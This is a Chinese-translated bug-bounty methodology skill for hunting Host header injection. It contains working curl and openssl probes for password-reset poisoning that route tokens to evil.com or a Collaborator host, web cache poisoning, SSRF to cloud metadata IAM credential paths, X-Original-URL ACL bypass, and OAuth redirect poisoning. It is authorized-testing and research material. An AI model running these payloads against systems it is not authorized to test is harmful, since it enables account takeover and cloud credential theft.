---
name: hunt-host-header
description: "Hunt Host Header Injection — password reset poisoning → ATO, web cache poisoning via unkeyed Host/X-Forwarded-Host, routing-based SSRF (Host picks upstream → cloud metadata/internal services), path-override SSRF/ACL-bypass (X-Original-URL/X-Rewrite-URL), OAuth redirect_uri/issuer poisoning, and absolute-URL link poisoning in emails. High to Critical when it reaches ATO or mass cache poisoning. Built on public Host-header research (PortSwigger 'Practical web cache poisoning' + James Kettle, and the classic password-reset-poisoning class). Use on any forgot-password flow, CDN/reverse-proxy-fronted app, OAuth/OIDC endpoint, or absolute-URL-in-email feature."
sources: portswigger_research, hackerone_public
report_count: 2
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-host-header/SKILL.md](../../../../skills/hunt-host-header/SKILL.md)

# HUNT-HOST-HEADER：Host 头注入

## 依据 / 来源

本技能基于公开的 Host 头攻击文献构建，而非凭空编造的 payload。
在报告中引用*技术来源*，绝不编造 ID：

- **密码重置投毒这一类**：权威 write-up 是 Skelet 在 Detectify 时期的
  "Practical HTTP Host header attacks"（Django `request.get_host()` → 密码重置链接
  的案例）。许多框架都从请求的 Host 构建重置 URL，却没有类似 `ALLOWED_HOSTS` 的
  允许列表。请引用框架，以及你实际观察到的 Host 反射行为。
- **通过未纳入缓存键的 Host / X-Forwarded-Host 实施 Web 缓存投毒**：PortSwigger Research，
  James Kettle，"Practical Web Cache Poisoning"（2018）与 "Web Cache Entanglement"（2020）。
  这两篇文章定义了未纳入缓存键的输入投毒，而 X-Forwarded-Host 投毒背后的机制正是它。
- **基于路由的 SSRF**：PortSwigger Research，"Cracking the lens" / routing-based SSRF
  （Host 头决定前端选择哪个上游）。

撰写报告时，请写出你实际复现的确切行为（反射的响应头、全新键上的缓存 HIT、
来自你的 Collaborator 的 OOB 命中）。**不要**复制未验证的 CVE 或 H1 ID，
缺少引用永远好过错误的引用。

---

## 高价值目标

能影响密码重置链接的 Host 头注入 = 严重（对任何用户都可实现 ATO）。

**价值最高的利用链：**

- **密码重置投毒 → ATO**：服务器从请求的 Host 构建重置链接；
  攻击者设置 `Host: evil.com`；受害者的重置邮件把 token 指向攻击者 →
  点击时 token 被捕获 → 完全接管账户（ATO）。事前接管变体：即使受害者只是*请求*
  自己的密码重置，也会把 token 泄露给 evil.com。
- **通过未纳入缓存键的 Host 实施 Web 缓存投毒**：CDN/反向代理缓存了把攻击者
  `X-Forwarded-Host` 反射进绝对 URL（script src、link、redirect）的响应 → 被投毒的
  条目会在该缓存键上提供给之后的每一位访问者 → 大规模 XSS/重定向/CSP 绕过。
- **基于路由的 SSRF**：前端使用*Host 头本身*选择上游；
  `Host: 169.254.169.254`（或内部主机名）会让它把你的请求转发到该目标
  → 云元数据 / 内部管理面板。
- **路径覆盖 SSRF / ACL 绕过**：IIS/ASP.NET/Spring 遵循 `X-Original-URL` /
  `X-Rewrite-URL` 来覆盖路由路径 → 到达边缘 ACL 认为已被拦截的 `/admin` 或内部端点。
  （与路由型 SSRF 处于不同层面，见 Phase 3。）
- **OAuth/OIDC 投毒**：Host 决定 `redirect_uri` 或 OIDC 的 `issuer` / discovery 文档 →
  窃取授权码或 token → ATO。

---

## 攻击面信号

```
Any password reset / forgot-password / email-verification / invite endpoint
Any app behind CDN/reverse proxy (Cloudflare, Varnish, Fastly, Akamai, Nginx, HAProxy)
OAuth/OIDC authorization + /.well-known/openid-configuration endpoints
Absolute URLs constructed from request Host (set-password links, share links, webhooks)
Email-sending endpoints (transactional mail, notifications)
Reverse proxies that may route by Host (k8s ingress, service mesh, internal forward proxies)
```

**危险的头候选（未纳入缓存键 / 被信任的输入）：**

```
Host                 X-Forwarded-Host      X-Host
X-Forwarded-Server   X-HTTP-Host-Override  Forwarded
X-Original-URL       X-Rewrite-URL         X-Override-URL   (path-override class)
```

---

## 逐步挖掘方法论

> 始终针对**你自己的**已注册测试账户进行测试。绝不请求其他用户的密码重置。

### Phase 1：密码重置投毒

```bash
# 1a. Override Host directly
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: evil.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"your-test-account@target.com"}'

# 1b. X-Forwarded-Host (behind reverse proxy that trusts it)
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" \
  -H "X-Forwarded-Host: evil.com" \
  -d "email=your-test-account@target.com"

# 1c. Host + X-Forwarded-Host combo, and X-Host
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" -H "X-Host: evil.com" \
  -d "email=your-test-account@target.com"

# 1d. Dual-Host / Host override smuggling: some stacks read the SECOND Host
printf 'POST /forgot-password HTTP/1.1\r\nHost: %s\r\nHost: evil.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 33\r\nConnection: close\r\n\r\nemail=your-test-account@target.com' "$TARGET" \
  | openssl s_client -quiet -connect $TARGET:443 2>/dev/null

# 1e. Absolute-URL injection: keep real Host, append attacker host so the
#     reset link becomes https://TARGET.evil.com/... or routes the token out
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET.evil.com" -d "email=your-test-account@target.com"

# 1f. Trailing-port / userinfo confusion (parsers that split on : or @)
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET:1@evil.com" -d "email=your-test-account@target.com"
```

**确认：** *在你自己的测试邮箱中*打开重置邮件，读取链接的主机。要让这成为真实发现项，
token 必须出现在攻击者控制的宿主下（`evil.com`、`$TARGET.evil.com` 或 Collaborator
域名）。**使用 Burp Collaborator 域名作为注入的 Host**，这样当受害者点击（或预览抓取器
抓取）时，你就能带外捕获 token 并拥有证据，见 Validation 一节。

### Phase 2：通过 Host / X-Forwarded-Host 实施 Web 缓存投毒

机制：这是一个**反射**类漏洞，而不是 OOB 类漏洞。注入的 Host 必须被*反射进响应体*
（绝对 URL、script 的 `src`、`<link href>`、`<base href>`、重定向的 `Location`，或
canonical/og:url），**并且**该响应必须被**缓存到你不控制的缓存键上**。缓存测试本身
预期不会有 Collaborator 回调；只有当受害者浏览器加载了被投毒的绝对 URL 时才会发生。

```bash
# 2a. Is the host reflected into the body?
curl -s https://$TARGET/ \
  -H "Host: $TARGET" -H "X-Forwarded-Host: canary-$RANDOM.example" \
  | grep -i "canary"

# 2b. Is the response cacheable, and what is the cache key?
curl -sI "https://$TARGET/?cb=$RANDOM" \
  | grep -iE "cache-control|cf-cache-status|x-cache|age|via|surrogate|vary"
#   Look for: X-Cache/CF-Cache-Status: HIT, nonzero Age, Via: varnish/fastly/cloudfront.
#   Check Vary: — if Vary does NOT include X-Forwarded-Host, the header is UNKEYED → poisonable.

# 2c. Prove poisoning: poison once, then fetch CLEAN (no injected header) on same key.
URL="https://$TARGET/?cb=poison$RANDOM"
curl -s "$URL" -H "X-Forwarded-Host: evilcdn.example" >/dev/null   # poison
curl -s "$URL" | grep -i "evilcdn.example"                        # clean victim view → reflected = POISONED
```

**必须排除的误报：**

- 只对*你自己的*请求出现的反射（因为该响应头被**纳入缓存键**，例如出现在 `Vary` 中，
  或 CDN 把 Host 包含在键中）**不是**投毒；确认 2c 在*省略*注入头的请求上返回
  payload。
- 每次都 `Age: 0` + `MISS` → 没有共享缓存 → 没有大规模影响。降级为仅自身影响 / 低危。
- 在声称“大规模”影响之前，从**第二台机器 / 全新出口 IP / 无痕窗口**确认影响范围。
  缓存作用域通常是按边缘节点 / 按 cookie / 按地域划分的。

### Phase 3：通过 Host 头实现 SSRF：两种截然不同的机制（不要混为一谈）

它们在不同层面工作。请分别测试；它们**不会**合成为一个请求。

**（3A）基于路由的 SSRF：Host 头选择上游。** 路径照常放在**请求行**上，就像普通请求
一样，因为元数据服务 / 内部主机提供的是普通 HTTP，只能看到你转发的请求行和请求头。
`X-Original-URL` 在这里无关紧要，EC2 IMDS 会忽略它。

```bash
# Correct routing-SSRF probe: path on the request line, Host steers the proxy upstream.
curl -s "https://$TARGET/latest/meta-data/" -H "Host: 169.254.169.254"
curl -s "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"

# GCP / Azure equivalents (still routing via Host):
curl -s "https://$TARGET/computeMetadata/v1/" \
  -H "Host: metadata.google.internal" -H "Metadata-Flavor: Google"
curl -s "https://$TARGET/metadata/instance?api-version=2021-02-01" \
  -H "Host: 169.254.169.254" -H "Metadata: true"

# Internal hostname / port routing:
curl -s "https://$TARGET/" -H "Host: localhost:6379"   # Redis behind the proxy
curl -s "https://$TARGET/" -H "Host: internal-admin.svc.cluster.local"

# Blind / no reflection? Point the Host at a Collaborator subdomain and watch for the
# proxy's outbound DNS/HTTP lookup — that proves the front-end resolves the attacker host.
curl -s "https://$TARGET/" -H "Host: $COLLAB"
```

**（3B）路径覆盖 SSRF / ACL 绕过：`X-Original-URL` / `X-Rewrite-URL`。** 这是
IIS/ASP.NET/Spring-Cloud-Gateway 的特性，应用会覆盖*路由路径*。真正的 Host 保持不变；
你绕过的是**边缘路径 ACL**，而不是控制上游。保留真实 Host。

```bash
# Reach an internal/blocked path the edge thought it denied. Real Host stays.
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Rewrite-URL: /internal/metrics"
# Diff against a direct GET /admin (which the edge blocks) — a different status/body proves override.
```

> 旧探测方式 `Host: 169.254.169.254` + `X-Original-URL: /latest/meta-data/` 是错误的：
> 这两个头在不同层面起作用，永远不会组合生效。元数据请用 3A，ACL 绕过请用 3B。

### Phase 4：OAuth / OIDC / SAML 投毒

```bash
# Does the authorization endpoint build redirect_uri / display URL from Host?
curl -s "https://$TARGET/oauth/authorize?response_type=code&client_id=app&redirect_uri=https://$TARGET/cb" \
  -H "Host: evil.com" | grep -iE "redirect|location|action="

# OIDC discovery: if issuer/endpoints reflect Host, the whole flow can be re-pointed.
curl -s "https://$TARGET/.well-known/openid-configuration" -H "X-Forwarded-Host: evil.com" \
  | grep -iE "issuer|authorization_endpoint|token_endpoint|jwks_uri"
```

**确认：** 授权码 / token 必须真正被交付到攻击者主机（在 Collaborator 上捕获）；
仅有反射字符串不构成 ATO。

### Phase 5：请求头模糊测试（Param Miner）

Burp 的 **Param Miner → Guess headers** 更快，能发现下方列表遗漏的未纳入缓存键或
影响缓存的请求头。手动扫描：

```bash
HOST_HEADERS=(X-Forwarded-Host X-Host X-Forwarded-Server X-HTTP-Host-Override \
  Forwarded X-Original-URL X-Rewrite-URL X-Override-URL X-Forwarded-Scheme)
for H in "${HOST_HEADERS[@]}"; do
  echo "=== $H ==="
  curl -s -I "https://$TARGET/" -H "$H: canary-$RANDOM.example" \
    | grep -iE "location|x-cache|cf-cache|age|set-cookie"
done
```

---

## 利用链表

| 发现项                                                 | 链接到                                            | 影响                         |
| ------------------------------------------------------ | ------------------------------------------------- | ---------------------------- |
| 重置链接主机 = 攻击者（自己的测试账户）                | Collaborator 主机注入 → 点击时捕获 token          | 严重：接管任意用户（ATO）    |
| X-Forwarded-Host 反射进绝对 URL 且可缓存、未纳入缓存键 | 投毒该键 → 干净请求返回 payload → 加载 XSS/重定向 | 高危：大规模缓存投毒         |
| 前端按 Host 路由                                       | `Host: 169.254.169.254` 路径放在请求行 → 凭据     | 高危/严重：SSRF → 云凭据     |
| `X-Original-URL` 覆盖路径                              | 到达边缘拦截的 `/admin`                           | 高危：ACL 绕过 / SSRF        |
| OAuth redirect_uri/issuer 由 Host 构建                 | 重新指向流程 → 在 Collaborator 捕获授权码/token   | 严重：通过窃取授权码实现 ATO |

---

## 验证（团队规范）

✅ **密码重置：****你自己的测试账户邮件**中的 token URL 使用攻击者控制的宿主。
最强的证明是用 **Collaborator** 主机注入，并显示链接被点击/预览时携带 token 的入站
HTTP 命中（OOB 捕获）。
✅ **缓存投毒：****省略**注入头的请求（全新出口 IP / 无痕会话）仍返回攻击者 payload
→ 证明共享缓存投毒。若受 Vary 键控，或只有 `MISS`/`Age:0`，则降级为低危。
✅ **路由型 SSRF：** 来自 `169.254.169.254` / 内部主机的真实响应体，**或**前端在你的
Collaborator 上产生 OOB DNS/HTTP 命中（盲打情形）。
✅ **路径覆盖：** 与被边缘拦截的直接请求相比，状态码/响应体差异证明覆盖生效。
✅ **OAuth/OIDC：** 授权码 / token 确实交付到攻击者主机（已捕获），而不仅仅是反射。

**始终排除误报：**

- 反射 ≠ 已缓存。只为你缓存 ≠ 为他人缓存（检查 `Vary`，换第二个 IP）。
- 返回 200 并回显你的 Host 字符串并不构成 SSRF，除非*响应内容*来自内部目标，或你的
  Collaborator 被触发。
- 某些邮件发送器会无视 Host，将链接改写为固定的 `SITE_URL`。HTTP 响应中的反射头
  并不能保证*邮件*被投毒；请检查邮件正文。

**严重性：**

- 重置 → 接管任意用户（ATO）：严重
- 路由型 SSRF → 云元数据凭据：严重（若凭据可用）/ 高危
- 缓存投毒 → 大规模 XSS/重定向（已证明共享键）：高危
- 路径覆盖 → 到达内部/管理路径：高危
- 仅反射、不可缓存、不在邮件中、无内部可达：低危 / 信息级
